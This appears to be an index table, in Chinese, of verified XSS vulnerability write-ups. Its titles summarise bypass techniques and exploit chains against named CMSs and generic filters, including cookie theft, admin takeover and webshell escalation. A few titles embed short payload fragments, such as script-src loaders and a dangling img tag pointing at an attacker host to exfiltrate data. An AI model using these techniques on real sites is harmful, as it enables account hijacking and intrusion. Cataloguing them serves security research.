| [Z-BlogPHP 管理员一次点击的组合链：CSRF 建含 `<script src>` 的插件 → 打开插件管理触发 XSS → 同源 AJAX 用 CVE-2018-8893 建管理员 shell → 借 shell 写免鉴权 con.php → 回调 → 删插件清痕](web-generic-xss-zblog-csrf-plugin-script-xss-same-origin-ajax-getshell-cleanup-chain.md) | verified | medium | 2026-12-21 |
| [ZBZCMS 前台留言接口 ajax.php?run=liuyan 未过滤 neirong：<script> 直插 info 表并在后台 liuyan.php 渲染成存储型 XSS](web-generic-xss-zbzcms-liuyan-guestbook-stored-xss.md) | verified | high | 2026-11-16 |
| [ZrLog 后台「其他设置」OtherWebSiteInfo 三字段无过滤存储型 XSS：webCm 写入后在前台页面原样渲染](web-generic-xss-zrlog-admin-otherwebsiteinfo-stored-config.md) | verified | high | 2026-11-07 |
| [ZTJmessage 公告百度富文本编辑器存储型 XSS：抓包去掉包裹的 p 标签让 script 原样入库执行](web-generic-xss-ztjmessage-announcement-baidu-editor-p-tag.md) | verified | medium | 2026-11-15 |
| [ZTJmessage 后台站点设置 stat_code 只做编码转换与 addslashes：第三方统计代码字段写入存储型 XSS](web-generic-xss-ztjmessage-siteinfo-statcode-stored.md) | verified | high | 2026-11-15 |
| [ZZCMS inc/top.php 搜索跳转把 POST lb/keyword 直接 echo 进 location.href：该文件未包含 conn.php 全局过滤，闭合 script 标签即登录用户反射型 XSS](web-generic-xss-zzcms-inc-top-search-lb-location-href-reflection.md) | verified | high | 2026-12-21 |
| [ZZCMS user/ask.php markit 把 Host/REQUEST_URI 写入后台非法操作记录：管理员查看时触发存储型 XSS](web-generic-xss-zzcms-ask-markit-bad-record-host-uri-stored.md) | verified | high | 2026-12-14 |
| [ZZCMS 前台 uploadimg_form.php：noshuiyin/imgid 两个 GET 参数未编码输出到隐藏 input value，双处反射型 XSS](web-generic-xss-zzcms-uploadimg-form-get-hidden-input-reflection.md) | verified | high | 2026-11-17 |
| [ZZCMS 前台用户资料 content 字段可越表单直写：stripfxg 反转义后在 /zt/show.php 展厅页输出存储型 XSS](web-generic-xss-zzcms-zt-show-user-content-stripfxg-stored.md) | verified | high | 2026-11-17 |
| [ZZCMS 后台 ad_manage.php keyword 反射型 XSS：stopsqlin 只查 REQUEST_URI 且区分大小写，POST 或 <Script> 大小写绕过](web-generic-xss-zzcms-admanage-keyword-request-uri-blacklist-bypass.md) | verified | high | 2026-11-17 |
| [ZZCMS 后台 siteconfig 网站统计代码 sitecount 经 stripfxg 反转义后写入 config.php，首页输出存储型 XSS](web-generic-xss-zzcms-siteconfig-sitecount-stripfxg-config-stored.md) | verified | high | 2026-11-17 |
| [ZZCMS 未过滤 Referer 头导致反射型 XSS：showmsg 与 location.href 拼接 HTTP_REFERER](web-generic-xss-referer-header-showmsg-reflection.md) | verified | high | 2026-11-08 |
| [「优先级」固定值字段改包注入 HTML 标签型 payload：绕过常规弹窗黑名单实现后台存储型 XSS](web-generic-xss-fixed-value-priority-field-html-tag-payload.md) | verified | low | 2026-11-08 |
| [严格 CSP 下的悬挂标记攻击：<base target> 吞入 CSRF Token 经 window.name 传递实现单次点击 CSRF](web-generic-xss-csp-dangling-markup-base-target-window-name-csrf.md) | verified | high | 2026-11-14 |
| [严格 CSP 禁止内联脚本但 img-src 允许外部源：未闭合 <img src="//attacker/ 悬挂吞入后续 HTML，页面数据随图片请求无 JS 外带](web-generic-xss-csp-img-src-star-dangling-img-exfil.md) | verified | high | 2026-12-14 |
| [严格 CSP（script-src 'self'）下的无括号 XSS：同源反代错误页 iframe 不带 CSP 头，覆写 TypeError.prototype.name 把报错信息变成代码，经 onerror=contentWindow.eval 在 iframe 域执行](web-generic-xss-csp-self-proxy-error-iframe-typeerror-name-onerror-eval.md) | verified | medium | 2026-11-21 |
| [个人资料工作经历字段未编码：管理员审核项目申请查看申请人信息时触发存储型 XSS](web-generic-xss-profile-workexperience-admin-review-stored.md) | verified | medium | 2026-11-17 |
| [二阶子域名劫持（坏链劫持）：目标页面引用的第三方脚本子域可被接管，声明后以目标源执行任意 JS 形成存储型 XSS](web-generic-xss-second-order-subdomain-takeover-thirdparty-script.md) | verified | medium | 2026-12-20 |
| [仅前端 URL 协议校验可绕过：图层 Source URL 存 javascript: URI，下载链接 href 点击触发存储型 DOM XSS](web-generic-xss-client-side-url-protocol-check-bypass-kml-download-href.md) | verified | high | 2026-12-14 |
| [从 JS 响应字段反推隐藏参数：uuid 参数闭合脚本字符串的反射型 XSS（含 redirectUrl 登录跳转）](web-generic-xss-hidden-param-js-response-uuid-reflection.md) | verified | medium | 2026-11-17 |
| [会员资料『自我介绍』回显在 textarea 内未编码：</textarea><script> 闭合文本域，跨账号查看资料触发存储型 XSS](web-generic-xss-profile-biography-textarea-breakout-stored.md) | verified | high | 2026-11-15 |
| [伪造请求头打存储型 XSS：服务端把 User-Agent / Referer 等请求头当可信数据原样入库，页面或后台日志渲染未编码时在管理员/查看者浏览器执行](web-generic-xss-forged-request-header-stored-xss.md) | verified | medium | 2026-12-22 |
| [信呼OA 登录失败日志信任 X-Forwarded-For：伪造 IP 写入 log 表，管理员查看“日志查看”页触发存储型 XSS 窃取后台会话](web-generic-xss-xinhu-oa-xff-login-log-stored-xss.md) | verified | high | 2026-11-22 |
| [全标签黑名单下的自定义标签 XSS：onfocus + tabIndex + URL 锚点自动聚焦触发](web-generic-xss-custom-tag-tabindex-anchor-onfocus-bypass.md) | verified | medium | 2026-11-13 |
| [公共数据可视化平台数据集包元数据未转义：dataset.xml 名称字段经 CDATA 注入脚本在平台主域形成存储型 XSS](web-generic-xss-dataset-xml-metadata-name-cdata-main-domain.md) | verified | high | 2026-12-21 |
| [关键字替换过滤下用 HTML 实体编码构造 iframe srcdoc 载荷：同源执行读 Cookie，data: iframe 因不透明源失败](web-generic-xss-srcdoc-html-entity-keyword-filter-bypass.md) | verified | high | 2026-11-17 |
| [内联 JS 字符串双重反射注入：\" 转义逃逸闭合字符串、闭合外层函数/条件后语法配平、/*/ 跨两次反射拼接注释实现免交互执行](web-generic-xss-js-double-reflection-syntax-rebalance-comment-stitch.md) | verified | high | 2026-12-19 |
| [内联 JSON 脚本上下文 XSS：text 进 default_composer_text，用 <<x> 哑标签绕过 HTML 标签剥离拼出 </script> 与任意标签](web-generic-xss-inline-json-script-close-nested-malformed-tag-strip-bypass.md) | verified | high | 2026-12-16 |
| [内联 script 字符串反射 XSS 绕特殊字符黑名单：fromCharCode 单参数 + .concat 链拼成单个字符串，减号表达式经 document.write 写回文档执行](web-generic-xss-script-context-fromcharcode-concat-document-write.md) | verified | high | 2026-12-21 |
| [冷门事件 oncontentvisibilityautostatechange 结合 content-visibility 绕过 XSS 过滤器自动触发](xss-cold-event-content-visibility-bypass.md) | verified | high | 2026-11-08 |
| [前端 escapeHTML 使用非全局 replace 只替换首个尖括号，前缀填充即可绕过](web-generic-xss-nonglobal-replace-first-match-bypass.md) | verified | high | 2026-11-05 |
| [前端 hash 路由参数直入 jQuery .html() 导致 DOM XSS](web-generic-xss-hash-route-param-jquery-html-sink.md) | verified | high | 2026-11-05 |
| [前端 indexOf 黑名单防外链绕过：`/\` 反斜杠顶替 `//` + 十进制整数 IP 规避 `.` 检查，经 message 驱动把 URL 写入 script/iframe src 实现同源脚本注入](web-generic-xss-backslash-decimal-ip-filter-bypass-script-src-injection.md) | verified | medium | 2026-12-21 |
| [前端 XSS 沙箱重写 Function.prototype.toString 隐藏函数源码的绕过：同源 iframe（srcdoc / javascript: 伪协议）新 realm 取原生 toString 调 parent.get_secret 读源码，Firefox 用 uneval()/toSource()](web-generic-xss-sandbox-tostring-hook-bypass-iframe-realm-uneval-tosource.md) | verified | high | 2026-12-15 |
| [前端字符黑名单与失效转义函数下属性逃逸 + 无尖括号事件处理器构造存储型 XSS 并外泄 DOM 业务数据](web-generic-xss-blacklist-attr-breakout-onmouseover-dom-exfil.md) | verified | high | 2026-11-08 |
| [前端沙箱遍历 document.all 用 defineProperty 把 innerHTML 设 noop 时 body 尚未解析（脚本输出在 head 执行，document.all 不含 body），document.body.innerHTML 漏 hook，可写 iframe srcdoc 绕过](web-generic-xss-sandbox-document-all-innerhtml-hook-miss-body.md) | verified | high | 2026-12-15 |
| [前端用 a.protocol 做协议黑名单校验：Safari 对 javascript://%0a 解析出空协议绕过黑名单，赋给 window.top.location 触发 DOM XSS](web-generic-xss-safari-anchor-protocol-blacklist-bypass.md) | verified | high | 2026-12-20 |
| [加载前污染 Object.prototype.documentMode=9：DOMPurify.isSupported 为假，sanitize 直接返回未过滤 HTML](web-generic-xss-dompurify-documentmode-issupported-prototype-pollution.md) | verified | medium | 2026-11-21 |
| [劫持 Function.prototype.apply 取回被包装的原生 Document.prototype.createElement：沙箱包装内 oldCreateElement.apply(...) 调用时 this 即原函数，覆盖 apply 触发一次即可还原](web-generic-xss-sandbox-createelement-wrapper-apply-hijack-recover-native.md) | verified | medium | 2026-12-15 |
| [华夏ERP V2.3 多业务模块存储型 XSS：采购商品、客户、供应商与收支项目字段未编码](web-generic-xss-xiahuia-erp-multi-module-stored.md) | verified | medium | 2026-11-06 |
| [双重 URL 解码差异配合 setTimeout 字符串参数导致 DOM XSS](web-generic-xss-double-url-decode-settimeout-sink.md) | verified | high | 2026-11-05 |
| [反射型 HTML 注入点做 Frame Injection / Frame Hijacking：注入 iframe 控制 src 即由恶意页 top.location 重定向钓鱼（历史版本 Cross Frame Scripting 窃键）](web-generic-xss-frame-injection-hijacking-iframe-src-top-redirect.md) | verified | medium | 2026-12-15 |
| [反射型 XSS 多层黑名单绕过：嵌套标签逃逸系统过滤、embed data URI 免事件执行、长串注释符填充绕过 WAF 长度盲区](web-generic-xss-nested-tag-breakout-waf-length-padding-data-uri.md) | verified | high | 2026-12-14 |
| [反射型 XSS 注入伪造登录表单：未闭合 textarea 吸收尾部 HTML 的同源钓鱼](web-generic-xss-reflected-form-phishing-textarea-absorb.md) | verified | high | 2026-11-17 |
| [反射型 XSS 黑名单绕过：三层 URL 编码绕过 onload= 过滤，svg onload 属性里实体化的括号仍被执行](web-generic-xss-multilayer-urlencode-svg-onload-entity-paren-bypass.md) | verified | medium | 2026-12-18 |
| [反射点在 alert 参数内且 bot 不点弹窗：闭合字符串后用逗号把外带塞进 alert 第二参数（window.open 先求值先执行），弹窗阻塞不影响 cookie 带出](web-generic-xss-alert-argument-comma-window-open-exfil.md) | verified | medium | 2026-12-18 |
| [反射进 hidden input 的参数被页面按钮 onclick 的 window.open(value) 当 URL 打开：注入 javascript:location.href=…+document.cookie 伪协议执行 XSS](web-generic-xss-hidden-input-value-window-open-javascript-uri.md) | verified | medium | 2026-12-21 |
| [反馈表单 imglist 参数服务端拼进 img src：闭合双引号注入 onerror 触发反射型 XSS](web-generic-xss-feedback-imglist-img-src-attribute-onerror.md) | verified | high | 2026-12-17 |
| [同一输入插入模板两处双引号字符串：末尾反斜杠转义模板引号跨过两插入点，`];alert(1)//\` 闭合语句执行](web-generic-xss-double-insertion-backslash-escape-template-quote.md) | verified | high | 2026-12-15 |
| [后台存储型 XSS 借管理员会话 CSRF 写文件：同源 fetch 读静态 token 上传插件或编辑 index.php 拿 shell（Textpattern / Evolution CMS）](web-generic-xss-admin-session-csrf-file-upload-edit-rce.md) | verified | high | 2026-11-12 |
| [后端 delScriptTag 仅删 script/style，直连接口绕过前端实体编码导致存储型 XSS](web-generic-xss-backend-script-style-blacklist-api-bypass.md) | verified | high | 2026-11-05 |
| [四处同步输出（双 JS + 双 HTML）XSS：嵌套模板 ${`…`} 与对象字面量配平，利用输出点长度限制截断多余括号](web-generic-xss-four-point-sync-nested-template-length-limit.md) | verified | high | 2026-11-15 |
| [固定长度（如 MD5 32 位）key 输入只校验长度不校验字符：用无意义前缀把 XSS 载荷补齐到精确长度，`12345678901<svg onload=alert(1)>` 恰为 32 字符](web-generic-xss-fixed-length-key-pad-payload-32-svg-onload.md) | verified | high | 2026-12-17 |
| [图片白名单上传但文件名未编码：附件/资料列表原样展示原始文件名形成存储型 XSS](web-generic-xss-upload-filename-stored.md) | verified | high | 2026-11-17 |
| [多商户后台广告位 IDOR 存储 XSS：shopBannerId 越权改他店 banner，picSrc 双引号闭合注入打全站商户 Cookie](web-generic-xss-banner-id-idor-picsrc-stored.md) | verified | medium | 2026-12-13 |
| [多点输出与逐点长度限制下的 eval 二次中转：用页面 JS 变量和元素 alt 属性拼载荷](web-generic-xss-multi-point-eval-variable-relay.md) | verified | medium | 2026-11-15 |
| [多输出点限长分片 + 注释吸收拼接：每段仅 12/15 字符，借 # 拆段输出到多个 <p title>，用 <script>/* … */ 跨段块注释吞掉 HTML 再拼出 alert(1)](web-generic-xss-length-limited-split-output-js-comment-stitch.md) | verified | high | 2026-12-17 |
| [子域指向未绑定站点的宝塔服务器：在 888 端口 phpMyAdmin 目录投放 HTML，以子域源（Cookie 不区分端口）读取父域 domain Cookie](web-generic-xss-subdomain-baota-888-phpmyadmin-dir-html-cookie-theft.md) | verified | medium | 2026-12-17 |
| [存储型 HTML 注入经密码找回邮件渲染：用户资料名称字段（customer_name）提交 HTML 标签，找回密码邮件正文把名称按 HTML 解析输出，可伪造表单钓鱼](web-generic-xss-stored-html-injection-profile-name-password-reset-email.md) | verified | medium | 2026-12-17 |
| [存储型 XSS 打审核管理员 bot 读页面源码：从 HTML 注释中的隐藏链接发现未公开查询接口，再转宽字节 SQLi](web-generic-xss-admin-bot-page-source-html-comment-hidden-api-discovery.md) | verified | medium | 2026-12-16 |
| [存储型 XSS 绕过 HTML 实体编码：img 属性逃逸 + String.fromCharCode 编码内联脚本，在管理员 PhantomJS 审核页窃取会话 Cookie](web-generic-xss-admin-review-img-attr-breakout-charcode.md) | verified | medium | 2026-11-14 |
| [存储型 XSS 编号化 payload 字典批量盲测：整份字典一次注入，按弹窗 alert 编号反查命中 payload](web-generic-xss-numbered-payload-dict-batch-stored-fuzz.md) | verified | medium | 2026-12-16 |
| [存储型 XSS 长度受限时的最短 payload：<script/src=//⑭.₨> 斜杠分隔无闭合标签 + 协议相对 IDN 短域名加载外部 JS](web-generic-xss-shortest-payload-script-src-idn-domain.md) | verified | high | 2026-11-14 |
| [学生管理系统后台编辑接口未编码回显：学生姓名/课程名字段注入 <script> 触发反射与存储 XSS](web-generic-xss-student-manage-admin-edit-echo-script.md) | verified | high | 2026-12-11 |
| [安装向导「公司名称」未编码回显：<script>alert(1)</script> 写入后登录页持久弹窗](web-generic-xss-installer-company-name-stored.md) | verified | medium | 2026-11-17 |
| [宝塔面板 6.x Linux 登录失败日志存储型 XSS 借管理员会话 CSRF 调 crontab toShell 计划任务反弹 shell](web-generic-xss-bt-panel-login-failure-log-stored-csrf-crontab-toshell-rce.md) | verified | high | 2026-12-20 |
| [客户端 extend 复制 __proto__ 替换配置对象原型 + String.replace 的 $` 替换模式闭合属性造成 XSS](web-generic-xss-client-extend-proto-inherited-replace-pattern.md) | verified | high | 2026-12-14 |
| [客户端原型污染 + for...in 继承键渲染：污染配置键经 .html() 写入 DOM 形成 XSS 打 bot](web-generic-xss-client-proto-pollution-forin-html-sink.md) | verified | medium | 2026-12-14 |
| [客户端原型污染黑名单归一化绕过：先查后剥离 [] 的解析器用 __pro[]to__ 还原 __proto__ 污染原型触发 DOM XSS](web-generic-xss-client-prototype-pollution-normalization-bypass.md) | verified | medium | 2026-12-13 |
| [客户端原型链污染库 gadget：污染 jQuery/Zepto/Sprint 的 wrapMap 与 fragment properties，拼进 innerHTML/attr 触发 XSS](web-generic-xss-client-prototype-pollution-library-wrapmap-gadget.md) | verified | medium | 2026-11-20 |
| [客户端原型链污染绕过 HTML 过滤器：污染 js-xss 的 whiteList/onTag/css 与 HtmlSanitizer 的 attributeWhitelist_ 放行 onerror](web-generic-xss-prototype-pollution-html-sanitizer-whitelist-bypass.md) | verified | medium | 2026-11-20 |
| [客服对话 HTML 实体编码绕过尖括号过滤：decodeHtmlEntities + innerHTML 导致存储型 XSS 窃取客服 Cookie](web-generic-xss-html-entity-decode-innerhtml-support.md) | verified | high | 2026-11-05 |
| [富文本 BBCode 嵌套标签属性逃逸 XSS：用户双引号被转义时用 [video][url=onload=alert(1);//]xixi[/url][/video]，借内层标签模板自带未转义引号闭合外层属性并注入 onload](web-generic-xss-bbcode-nested-tag-quote-breakout-onload.md) | verified | high | 2026-12-15 |
| [属性内联 JS 只转义字面单引号，&apos; 实体在 HTML 解析阶段还原导致闭合](web-generic-xss-apos-entity-attribute-js-breakout.md) | verified | medium | 2026-11-05 |
| [属性反射 XSS 绕过 WAF 黑名单：未收录的 svg 标签 + onauxClick 事件 + 反引号 alert`...` 替代被过滤的圆括号](web-generic-xss-attribute-reflection-onauxclick-backtick-bypass.md) | verified | high | 2026-12-16 |
| [嵌入页允许 javascript: 伪协议造成反射型 XSS：读取 localStorage 中的 Cognito 三件套令牌外带，注销/关窗/改密不吊销 refresh token 形成持久型 ATO](web-generic-xss-javascript-uri-iframe-localstorage-cognito-persistent-ato.md) | verified | medium | 2026-12-14 |
| [工单系统 GET 参数直出反射型 XSS：repair_show_print.php 的 UserName 与 ajax_check.php 的 checkedproid](web-generic-xss-repair-print-ajax-check-get-param-reflect.md) | verified | high | 2026-12-11 |
| [幕布（Electron 笔记）文档节点 id 属性逃逸存储型 XSS：保存 define JSON 的 nodes[].id 拼入 div id 属性，" onmouseover 注入外链 script，分享/精选浏览与客户端自动同步后触发 Electron RCE](web-generic-xss-outline-node-id-attribute-breakout-electron-rce.md) | verified | high | 2026-12-16 |
| [恶意广告图片隐写 JS：canvas getImageData 逐像素取蓝色通道还原 75 字符并 eval，前置 -apple-system 字体探测与 body.style.cssText 门控只向 Safari 投放](web-generic-xss-malvertising-image-stego-canvas-getimagedata-eval-font-gate.md) | verified | high | 2026-12-18 |
| [打卡活动 Markdown 编辑器存储型 XSS：借分享二维码公开海报让任意扫码者触发](web-generic-xss-share-qrcode-markdown-stored.md) | verified | medium | 2026-11-11 |
| [扩展内容脚本信任 DOM 事件属性：document.createEvent + Object.defineProperty 伪造“只读”的 KeyboardEvent.code 为 <img onerror>，写入 innerHTML 触发 XSS（防御校验 isTrusted）](web-generic-xss-browser-extension-synthetic-keyboard-event-code-innerhtml-istrusted.md) | verified | high | 2026-12-20 |
| [把页面 jQuery 的 CDN 引用打失败使其回落加载旧版 jQuery + $(location.hash)：URL 超长（9000+ 字符）让 CDN 拒绝请求，旧版 jQuery 把 hash 里的 <img onerror> 当 HTML 创建并执行](web-generic-xss-jquery-cdn-load-fail-fallback-old-version-hash-selector.md) | verified | medium | 2026-12-22 |
| [按参数检测 `<.*>` 的 XSS 过滤器跨参数拆分绕过：`</script//` 与 `><svg/onload=...>` 分放两个 GET 参数拼出合法 script 结束标签](web-generic-xss-split-script-end-tag-across-params-filter-bypass.md) | verified | high | 2026-12-15 |
| [插件目录页面把 get_post_meta 取出的版本号直接拼进 HTML：插件作者在 version 字段注入脚本形成存储型 XSS，可劫持开发者账号蠕虫化扩散](web-generic-xss-wordpress-plugin-directory-version-meta-unescaped-stored.md) | verified | medium | 2026-12-14 |
| [无头管理员机器人触发的存储型 XSS：无出网条件下把敏感接口结果 POST 回站内评论框，再从前台读回](web-generic-xss-headless-admin-bot-inapp-comment-echo-exfil.md) | verified | high | 2026-12-12 |
| [无过滤 XSS 自动触发标签/事件向量清单：svg onload、img onerror、details open ontoggle、autofocus onfocus、body onscroll、marquee onstart、keygen/isindex 与 link import、javascript: 伪协议](web-generic-xss-auto-trigger-tag-event-vectors.md) | verified | high | 2026-12-17 |
| [旧版 Chrome XSS Auditor 绕过：JS 字符串内 </script><script> 闭合重启脚本块，换行被服务端替换为 <br /> 既造成响应与 URL 失配，又让 /<br / 成为正则字面量使 eval(atob(location.hash)) 照常执行](web-generic-xss-chrome-xss-auditor-br-regex-script-breakout-bypass.md) | verified | medium | 2026-12-22 |
| [旧版 IE .eml（message/rfc822）MIME 嗅探 XSS：在 .eml 内放指向 text/plain 端点的 iframe，即可把纯文本响应按 HTML 渲染（Windows 8.1 及以下）](web-generic-xss-ie-eml-message-rfc822-iframe-mime-sniff.md) | verified | medium | 2026-12-20 |
| [未加引号的属性值回显（value=30）被空格截断后追加新属性：输入 30 autofocus onfocus=alert(1) 无需引号与尖括号即触发 onfocus XSS](web-generic-xss-unquoted-attribute-value-space-breakout-autofocus-onfocus.md) | verified | high | 2026-12-17 |
| [未授权新增热点问题接口导致后台存储型 XSS](web-generic-xss-unauth-stored-xss-hot-question.md) | verified | high | 2026-11-05 |
| [极端字符黑名单 XSS：ES6 标签模板调用（tagged template）替代圆括号与点号，串联 atob/伪协议/十进制 IP 执行](web-generic-xss-tagged-template-blacklist-bypass.md) | verified | medium | 2026-11-14 |
| [极致CMS ErrorController index 直接 echo msg 的反射型 XSS](web-generic-xss-jizhicms-error-msg-reflect.md) | verified | high | 2026-11-17 |
| [极致CMS 前台文章标题存储型 XSS：后台内容列表 layui table 列定义直接输出 title，管理员打开列表即执行并窃取 Cookie](web-generic-xss-jizhicms-front-article-title-admin-layui-stored-xss.md) | verified | high | 2026-11-22 |
| [极致CMS 文章标题实体编码入库被后台编辑保存二次解码：editarticle 无参 frparam 原样回写，恢复 HTML 标签触发存储型 XSS](web-generic-xss-jizhicms-article-title-entity-edit-redecode-stored.md) | verified | high | 2026-11-22 |
| [极致CMS 留言 IP 经 GetIP() 盲信 CDN-SRC-IP 头：恶意头原样入库，后台留言详情 input value 未编码触发存储型 XSS 窃取管理员 Cookie](web-generic-xss-jizhicms-message-getip-cdn-src-ip-admin-stored-xss.md) | verified | high | 2026-11-22 |
| [某 WordPress 表单插件表单记录存储型 XSS 链：wp_kses 放行 id/class → 借后台初始化 JS 的 panelInit/toggleAllowedShortcodes 自动点击提交 posts-filter 表单 → 触发预览 POST 反射 XSS 接管管理员](web-generic-xss-wordpress-form-record-wp-kses-id-class-dom-chain-admin-preview.md) | verified | medium | 2026-12-22 |
| [某 WordPress 表单插件预览参数 before_html/after_html 反射型 XSS：在 on[entry_key]load 事件名中插入 [entry_key] 占位串，服务端渲染前删除使浏览器 XSS 过滤失效](web-generic-xss-wordpress-form-preview-entry-key-filter-bypass-post-xss.md) | verified | medium | 2026-12-22 |
| [标签/属性正则过滤的 HTML 词法差异绕过：省略 > 的未闭合标签、</style > 内空白、on 与 = 换行拆开](web-generic-xss-tag-regex-html-tokenizer-bypass.md) | verified | high | 2026-11-14 |
| [标签过滤正则 /<[a-zA-Z]/ 只看字母开头的标签：<% / <! / <? / </ 都能绕过，IE9/10 下 <% contenteditable onresize=alert(document.domain)> 无交互执行；父页 x-ua-compatible IE=9 让跨域 iframe 继承旧文档模式](web-generic-xss-tag-regex-letter-filter-bypass-ie-contenteditable-onresize.md) | verified | medium | 2026-12-22 |
| [桌面 Markdown 渲染器内 JS 自动点击 file:// 链接拉起本机应用：MWeb 中 file:///Applications/Calculator.app 弹计算器的「伪 RCE」](web-generic-xss-mweb-file-scheme-link-autoclick-launch-app-pseudo-rce.md) | verified | medium | 2026-12-17 |
| [模板字符串吸收未闭合引号与跨输出代码：双 JS 输出点、符号过滤下的 XSS 构造](web-generic-xss-template-literal-absorbs-unclosed-quote.md) | verified | high | 2026-11-10 |
| [污染 Object.prototype.CLOSURE_BASE_PATH 劫持 Closure 依赖加载：goog.require 从 data: URI 执行攻击者脚本](web-generic-xss-closure-base-path-prototype-pollution-data-uri-script.md) | verified | medium | 2026-11-21 |
| [注册资料存储型 XSS 盲打管理员审核页：外带含凭据的 Cookie 并重放接管后台](web-generic-xss-profile-review-blind-cookie-replay-admin.md) | verified | high | 2026-12-14 |
| [注册资料未编码导致后台用户列表存储型盲打 XSS](web-generic-xss-admin-blind-stored-registration.md) | verified | high | 2026-11-05 |
| [浏览器三段解码顺序与 SVG 黑魔法：HTML→URL→JS 编码的上下文差异、raw text 元素不解码实体，svg 外部元素切 XML 解析后 script 内实体才生效](web-generic-xss-decode-order-html-url-js-svg-entity.md) | verified | high | 2026-11-17 |
| [浏览器扩展 content script 电话正则重渲染 DOM XSS：把文本节点 data 赋给 innerHTML 激活惰性 HTML，在 accounts.google.com/facebook.com 执行](web-generic-xss-browser-extension-content-script-phone-regex-innerhtml-reparse.md) | verified | high | 2026-11-22 |
| [浏览器新标签页 top sites 标题未转义存储型 XSS：网页 <title> 的 HTML 进入高权限 NTP 上下文（chrome.* EoP）](web-generic-xss-browser-ntp-topsites-title-privileged-page-xss.md) | verified | high | 2026-11-13 |
| [浏览器新标签页（NTP）接管链：跨子域 cookie 注入 + 同源错误页 localStorage 投毒，持久控制高权限内置页并窃取账户令牌](web-generic-xss-browser-ntp-cookie-localstorage-privileged-page-takeover.md) | verified | high | 2026-11-13 |
| [熊海CMS download.php 的 page 参数反射型 XSS：闭合 title 标签后注入 script](web-generic-xss-xhcms-download-page-title-reflected.md) | verified | high | 2026-11-16 |
| [熊海CMS 前台 contact 的 page 参数反射型 XSS 与后台资料设置 manageinfo 多字段存储型 XSS：addslashes 不防 HTML 输出](web-generic-xss-xhcms-contact-reflected-manageinfo-stored.md) | verified | high | 2026-11-16 |
| [熊海CMS 后台 adset.php 广告内容回显在 textarea 中未编码：</textarea><script> 闭合标签形成存储型 XSS](web-generic-xss-xhcms-adset-ad1-textarea-breakout.md) | verified | high | 2026-11-15 |
| [熊海CMS 留言昵称存储型 XSS：只对 content 做 strip_tags，name 未过滤入库并在文章/留言页原样输出](web-generic-xss-xhcms-comment-nickname-stored.md) | verified | high | 2026-11-16 |
| [用页面内 CSP img-src 白名单定向拦截请求：阻断 logout 302 到 IdP 保留 SSO 会话，并把 CSP 违规触发的 img onerror 当作 OAuth 跨步流程的 step 回调](web-generic-xss-csp-img-src-block-idp-redirect-onerror-step-flow.md) | verified | high | 2026-12-16 |
| [电影 CMS admin/edituser.php 把 POST id 拼进 script 内 location.replace 字符串：</script>');<script> 闭合跳出，二次反射 XSS](web-generic-xss-moviecms-admin-edituser-post-id-script-breakout.md) | verified | high | 2026-12-16 |
| [电影 CMS user/payreturn.php 的 orderid 参数 echo 直出：未编码反射型 XSS（同参数继续拼 d_ddcenter 查询）](web-generic-xss-moviecms-payreturn-orderid-echo-reflected.md) | verified | high | 2026-12-16 |
| [留言板字段只做 SQL 注入过滤（injCheck）不做 HTML 编码：后台留言管理页存储型 XSS 窃取管理员 Cookie](web-generic-xss-guestbook-injcheck-only-admin-cookie.md) | verified | high | 2026-12-13 |
| [留言标题存储型 XSS：事件黑名单漏掉 onstart/onfocus，marquee onstart 载荷经后台删除确认弹窗触发窃取管理员 Cookie](web-generic-xss-guestbook-title-marquee-onstart-blacklist-gap.md) | verified | high | 2026-12-14 |
| [短 payload XSS 的外部 JS 托管：兼容字符缩短自有域名 + HTTPS 302 跳转，规避 DNS 重定向的证书不匹配](web-generic-xss-short-payload-idn-domain-https-redirect-hosting.md) | verified | high | 2026-12-14 |
| [禁用 eval 时把字符串变成函数：借 window.name/self/this 与属性取值构造 alert 函数](web-generic-xss-no-eval-string-to-function-window-property.md) | verified | high | 2026-11-15 |
| [站点用 JS 覆盖 alert/confirm/prompt 等原生函数时的绕过：空白 iframe 的 contentWindow 取回原生函数（Hash+onpageshow 长 payload / document.writeIn 短 payload），或 `<iframe src="javascript:alert(document.domain)">` 靠源继承拿同源新 DOM 执行](web-generic-xss-iframe-contentwindow-native-alert-override-origin-inheritance.md) | verified | medium | 2026-12-15 |
| [管理员 Bot 场景的 hostname 反射 XSS：校验分支未转义 new URL().hostname，%0C 合成 SVG onload + location.hash.slice(1) eval 外带 cookie](web-generic-xss-hostname-reflection-formfeed-svg-hash-eval.md) | verified | high | 2026-11-15 |
| [管理端 XSS 借 XHR 请求 localhost 管理端点绕过 REMOTE_ADDR 白名单（客户端 SSRF）并落地命令执行](web-generic-xss-xhr-localhost-ip-allowlist-bypass-rce.md) | verified | medium | 2026-12-14 |
| [管理端 XSS 借 XHR 读取 file:// 本地文件：在浏览器所在主机上取 /etc/passwd 与 SSH 私钥](web-generic-xss-xhr-file-protocol-local-file-read.md) | verified | medium | 2026-12-14 |
| [统计像素/日志服务盲 XSS：从二进制 strings 还原 awk 日志处理命令，对照 nginx log_format 定位可注入请求头字段](web-generic-xss-log-pipeline-field-deduction-blind-xss.md) | verified | medium | 2026-12-14 |
| [编辑器图片引用短标签 [img|URL|alt] 的 URL 位属性逃逸存储型 XSS：过滤 < 不过滤引号与 >，用引号闭合并平衡渲染器补引号](web-generic-xss-img-shorttag-url-attribute-injection.md) | verified | high | 2026-12-14 |
| [自定义标签 onfocus XSS 的 autofocus 自动触发变体：Chrome 对任意可聚焦元素支持 autofocus，配合 tabindex/contenteditable/-webkit-user-modify 无需锚点与交互即触发](web-generic-xss-custom-tag-autofocus-onfocus-auto-trigger.md) | verified | medium | 2026-12-13 |
| [蚁剑数据库查询结果渲染 XSS：JSP/ASP/ASPX 自定义 shell 查询出的表数据未转义，借 Electron nodeIntegration 在操作员主机执行命令](web-generic-xss-antsword-db-query-result-electron-rce.md) | verified | medium | 2026-11-21 |
| [蚁剑（AntSword）客户端反制：恶意 webshell 返回页在客户端渲染触发 XSS，借 Electron Node 能力执行命令（CVE-2020-25470 等）](web-generic-xss-antsword-webshell-response-electron-rce.md) | verified | medium | 2026-11-17 |
| [表单 name="action" 控件覆盖 form.action（LegacyOverrideBuiltIns）：正则读到 [object HTMLInputElement] 放行，submit 仍走 javascript: 协议的真 action](web-generic-xss-form-action-named-control-override-javascript-uri.md) | verified | high | 2026-12-17 |
| [评论区站内链接自动转 a 标签时未转义作品标题：标题载荷 + 评论引用组合成二次存储 XSS](web-generic-xss-comment-autolink-title-unescaped-stored.md) | verified | high | 2026-11-11 |
